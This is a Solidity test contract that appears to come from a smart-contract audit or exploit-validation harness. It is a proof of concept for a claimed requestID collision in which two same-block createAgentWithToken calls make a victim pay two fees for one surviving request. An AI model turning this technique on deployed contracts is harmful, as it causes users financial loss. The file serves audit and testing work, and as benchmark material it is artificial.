// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L10_r1 is ExhibitHarness {
    uint256 constant COST = 1e18;
    address constant FEE_WALLET = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;

    address victim;
    uint256 victimBefore;
    bytes32 rid1;
    bytes32 rid2;

    function _setup() internal {
        // admin configures payment rail
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        victim = makeAddr("victim205");
        mockToken.mint(victim, 10 * COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // register what to watch BEFORE any funds move
        _victim(victim);
        _protocol(FEE_WALLET);
        victimBefore = mockToken.balanceOf(victim);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        bytes32 pid = bytes32("project-205");
        string memory prop = "base64proposal-205";

        // 1) victim creates first agent request and pays the fee
        vm.startPrank(victim);
        rid1 = blueprint.createAgentWithToken(pid, prop, address(0), "https://server1", address(mockToken));

        // 2) same block, same projectId + same base64Proposal, different serverURL:
        //    requestID = keccak(ts, user, proposal, chainid, pid, index=0) -> claimed to collide
        bool ok;
        try blueprint.createAgentWithToken(pid, prop, address(0), "https://server2", address(mockToken)) returns (
            bytes32 r
        ) {
            rid2 = r;
            ok = true;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        // If the second call reverts, no overwrite can happen and the claim is invalid
        assertTrue(ok, "second createAgent reverted: request cannot be overwritten");

        // Harmful outcome: identical requestID, first request's stored data overwritten
        assertEq(rid1, rid2, "requestIDs differ: no collision/overwrite occurred");

        // Victim paid two fees but only one request can ever be finalized
        assertEq(mockToken.balanceOf(victim), victimBefore - 2 * COST, "victim did not pay double fee");

        // Finalization probe: worker picks up the single surviving request
        vm.prank(workerAddress);
        bool accepted = blueprint.submitDeploymentRequest(pid, rid1);
        assertTrue(accepted, "submitDeploymentRequest failed for surviving request");

        // Despite two paid requests, both deployment list entries point to the same requestID
        (, , bytes32[] memory deps) = blueprint.getProjectInfo(pid);
        assertTrue(deps.length >= 2, "expected two deployment list entries");
        assertEq(deps[0], deps[1], "deployment list entries should be the duplicated (collided) requestID");
    }
}
